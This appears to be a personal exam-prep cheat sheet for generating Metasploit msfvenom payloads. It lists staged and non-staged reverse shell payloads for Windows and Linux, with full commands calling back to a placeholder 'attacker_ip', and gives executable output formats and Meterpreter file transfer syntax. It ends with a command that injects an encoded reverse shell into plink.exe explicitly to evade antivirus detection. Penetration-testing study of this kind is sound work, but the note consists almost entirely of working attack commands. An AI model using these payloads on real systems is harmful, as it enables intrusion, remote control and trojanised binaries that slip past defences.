## Goals
* To create MSF payloads
* Allowed in exam
* Web full shell: https://github.com/lethanhtung01011980/Notes/wiki/Create-reverse-shell-payload

## Staged vs. non-staged payloads
* Default in MSF is staged payload.
* List payload: `msfvenom -l payload`
* To filter payload: `msfvenom -l payload | grep linux | grep shell_reverse_tcp`
* To list format: ` msfvenom -l format`
* sessions 1
* shell

Non-staged: Payload in one go. windows/shell_reverse_tcp
* nc -lnvp
* `msfvenom -p windows/shell_reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_nonstaged.py`

Staged: Payload in two parts. windows/shell/reverse_tcp
* Use multi-handler: [here](https://github.com/lethanhtung01011980/Notes/wiki/Create-reverse-shell-listener)
* `msfvenom -p windows/shell/reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_staged.py`

For Linux
* linux/x64/shell_reverse_tcp
* linux/x86/shell_reverse_tcp
* linux/x64/shell/reverse_tcp
* linux/x86/shell/reverse_tcp

## Executable output
* Windows: `-f exe -o win_shell_reverse_nonstaged`
* Linux: `-f elf -o linux_shell_reverse_nonstaged`

## Upload and download
* Must use `\\`: `meterpreter > upload /usr/share/windows-binaries/nc.exe c:\\Users\\Offsec`
* Can use double quote or `\\`: `download "c:\Windows\system32\calc.exe" /tmp/calc.exe`

## Inject a payload into an existing PE executable
To avoid AV detection
* `msfvenom -p windows/shell_reverse_tcp LHOST=attacker-ip LPORT=4444 -f exe -e x86/shikata_ga_nai -i 9 -x /usr/share/windows-binaries/plink.exe -o shell_reverse_msf_encoded_embedded.exe`
